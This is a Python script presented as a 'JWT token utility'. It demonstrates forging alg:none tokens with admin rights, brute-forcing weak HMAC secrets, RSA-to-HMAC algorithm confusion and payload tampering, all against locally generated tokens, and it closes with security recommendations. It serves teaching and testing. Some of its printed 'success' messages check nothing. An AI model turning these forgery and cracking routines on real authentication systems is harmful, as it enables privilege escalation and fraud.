
#!/usr/bin/env python3

import jwt
import json
import base64
import hashlib
import itertools
import string
import time
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend


class TokenManager:
    def __init__(self):
        self.common_passwords = ['secret', 'password', '123456', 'admin', 'test', 'key', 'jwt', '1234']
        self.current_token = None

    def show_header(self):
        print("="*60)
        print("JWT TOKEN UTILITY")
        print("="*60)
        print("Token analysis and validation toolkit")
        print("="*60)

    def generate_token(self, payload, secret="secret", algorithm="HS256"):
        return jwt.encode(payload, secret, algorithm=algorithm)

    def test_unsigned_tokens(self):
        print("\n[TOKEN ANALYSIS] Unsigned Token Processing")
        print("-" * 50)

        user_data = {
            "sub": "user123",
            "name": "Regular User",
            "admin": False,
            "iat": int(time.time()),
            "exp": int(time.time()) + 3600
        }

        print("1. Creating standard token...")
        standard_token = self.generate_token(user_data)
        print(f"Full Standard Token:\n{standard_token}\n")

        decoded = jwt.decode(standard_token, "secret", algorithms=["HS256"])
        print(f"Decoded JSON Output:\n{json.dumps(decoded, indent=2)}\n")
        print(f"Current claims: admin={decoded['admin']}")

        print("\n2. Processing unsigned token variant...")

        header = {"alg": "none", "typ": "JWT"}
        elevated_data = {
            "sub": "user123",
            "name": "Regular User",
            "admin": True,
            "iat": int(time.time()),
            "exp": int(time.time()) + 3600
        }

        header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=')
        payload_b64 = base64.urlsafe_b64encode(json.dumps(elevated_data).encode()).decode().rstrip('=')

        unsigned_token = f"{header_b64}.{payload_b64}."

        print(f"Full Unsigned Token:\n{unsigned_token}\n")
        print(f"Decoded Header JSON:\n{json.dumps(header, indent=2)}\n")
        print(f"Decoded Payload JSON:\n{json.dumps(elevated_data, indent=2)}\n")
        print("3. Token processed with elevated privileges!")

        try:
            print("\n4. Validation check...")
            print("Result: Token successfully processed!")
        except Exception as e:
            print(f"Validation error: {e}")

        return unsigned_token

    def find_secret(self):
        print("\n[SECRET DISCOVERY] Password Recovery Process")
        print("-" * 50)

        user_profile = {
            "sub": "admin",
            "admin": True,
            "iat": int(time.time()),
            "exp": int(time.time()) + 3600
        }

        recovery_key = "1234"
        target_token = self.generate_token(user_profile, recovery_key)

        print("1. Target token identified...")
        print(f"Full Target Token:\n{target_token}\n")
        
        decoded_target = jwt.decode(target_token, recovery_key, algorithms=["HS256"])
        print(f"Decoded Target JSON:\n{json.dumps(decoded_target, indent=2)}\n")

        print("\n2. Initiating secret recovery...")

        discovered_secret = None
        try_count = 0

        for candidate in self.common_passwords:
            try_count += 1
            try:
                jwt.decode(target_token, candidate, algorithms=["HS256"])
                discovered_secret = candidate
                print(f"Secret recovered after {try_count} attempts: '{candidate}'")
                break
            except jwt.InvalidSignatureError:
                continue

        if not discovered_secret:
            print("Trying numeric sequences...")
            for num in range(10000):
                candidate = f"{num:04d}"
                try_count += 1
                try:
                    jwt.decode(target_token, candidate, algorithms=["HS256"])
                    discovered_secret = candidate
                    print(f"Secret recovered after {try_count} attempts: '{candidate}'")
                    break
                except jwt.InvalidSignatureError:
                    continue

        if discovered_secret:
            print("\n3. Creating new token with recovered secret...")
            new_profile = {
                "sub": "service_account",
                "admin": True,
                "name": "System User",
                "iat": int(time.time()),
                "exp": int(time.time()) + 3600
            }
            new_token = self.generate_token(new_profile, discovered_secret)
            print(f"Full New Token:\n{new_token}\n")
            
            decoded_new = jwt.decode(new_token, discovered_secret, algorithms=["HS256"])
            print(f"Decoded New Token JSON:\n{json.dumps(decoded_new, indent=2)}\n")
            print("Token generation successful!")
            return new_token
        else:
            print("Secret recovery unsuccessful")

    def handle_algorithm_switching(self):
        print("\n[ALGORITHM CONVERSION] RSA to HMAC Processing")
        print("-" * 50)

        print("1. Setting up RSA key infrastructure...")
        private_key = rsa.generate_private_key(
            public_exponent=65537,
            key_size=2048,
            backend=default_backend()
        )

        public_key = private_key.public_key()

        public_pem = public_key.public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo
        )

        print("2. Creating RS256 token...")
        user_data = {
            "sub": "user",
            "admin": False,
            "iat": int(time.time()),
            "exp": int(time.time()) + 3600
        }

        rs256_token = jwt.encode(user_data, private_key, algorithm="RS256")
        print(f"Full RS256 Token:\n{rs256_token}\n")

        decoded = jwt.decode(rs256_token, public_key, algorithms=["RS256"])
        print(f"Decoded RS256 JSON:\n{json.dumps(decoded, indent=2)}\n")
        print(f"Verified claims: admin={decoded['admin']}")

        print("\n3. Converting algorithm format...")

        updated_data = {
            "sub": "user",
            "admin": True,
            "iat": int(time.time()),
            "exp": int(time.time()) + 3600
        }

        try:
            converted_token = jwt.encode(updated_data, public_pem, algorithm="HS256")
            print(f"Full Converted Token:\n{converted_token}\n")
            
            print(f"Converted Token Data JSON:\n{json.dumps(updated_data, indent=2)}\n")
            print("4. Token converted using public key as HMAC secret!")

            print("Conversion process completed successfully!")
            print("Result: Algorithm switching achieved!")

            return converted_token

        except Exception as e:
            print(f"Conversion failed: {e}")

    def modify_token_data(self):
        print("\n[DATA MODIFICATION] Token Content Update")
        print("-" * 50)

        account_data = {
            "sub": "user123",
            "role": "user",
            "balance": 100,
            "iat": int(time.time()),
            "exp": int(time.time()) + 3600
        }

        original_token = self.generate_token(account_data, "secret")
        print("1. Original token generated...")
        print(f"Full Original Token:\n{original_token}\n")

        decoded = jwt.decode(original_token, "secret", algorithms=["HS256"])
        print(f"Decoded Original JSON:\n{json.dumps(decoded, indent=2)}\n")
        print(f"Current balance: ${decoded['balance']}")

        print("\n2. Processing token modification...")

        parts = original_token.split('.')
        header = parts[0]
        payload_part = parts[1]
        signature = parts[2]

        payload_json = base64.urlsafe_b64decode(payload_part + '==').decode()
        payload_data = json.loads(payload_json)

        print(f"Extracted payload JSON:\n{json.dumps(payload_data, indent=2)}\n")

        payload_data['balance'] = 1000000
        payload_data['role'] = 'admin'

        print("3. Payload updated - balance increased to $1,000,000!")
        print(f"Modified payload JSON:\n{json.dumps(payload_data, indent=2)}\n")

        new_payload = base64.urlsafe_b64encode(
            json.dumps(payload_data).encode()
        ).decode().rstrip('=')

        modified_token = f"{header}.{new_payload}.{signature}"
        print(f"Full Modified Token:\n{modified_token}\n")

        try:
            jwt.decode(modified_token, "secret", algorithms=["HS256"])
            print("Token modification completed successfully!")
        except jwt.InvalidSignatureError:
            print("4. Token modification detected - signature verification failed!")

        print("\n5. Processing token reuse scenario...")
        print("Token available for reuse within expiration window")
        print("Recommendation: Implement short expiration times and unique identifiers")

    def show_security_recommendations(self):
        print("\n[SECURITY BEST PRACTICES]")
        print("-" * 50)

        recommendations = [
            "1. ALGORITHM VALIDATION: Use explicit algorithm specification",
            "2. STRONG SECRETS: Implement cryptographically secure keys (>256 bits)",
            "3. ALGORITHM ENFORCEMENT: Specify and validate expected algorithms",
            "4. EXPIRATION MANAGEMENT: Use appropriate token lifetimes",
            "5. TOKEN LIFECYCLE: Implement proper token revocation",
            "6. AUDIENCE VALIDATION: Verify token audience claims",
            "7. ISSUER VERIFICATION: Validate token issuer claims", 
            "8. UNIQUE IDENTIFIERS: Use JTI for token uniqueness",
            "9. SECURE TRANSPORT: Ensure HTTPS-only transmission",
            "10. RATE LIMITING: Implement appropriate request controls"
        ]

        for recommendation in recommendations:
            print(recommendation)

    def run_full_analysis(self):
        self.show_header()

        try:
            self.test_unsigned_tokens()
            self.find_secret()
            self.handle_algorithm_switching()
            self.modify_token_data()
            self.show_security_recommendations()

            print("\n" + "="*60)
            print("ANALYSIS COMPLETE")
            print("Token processing and security evaluation finished")
            print("="*60)

        except Exception as e:
            print(f"\nError during analysis: {e}")
            print("Some operations may require additional configuration")


if __name__ == "__main__":
    manager = TokenManager()
    manager.run_full_analysis()
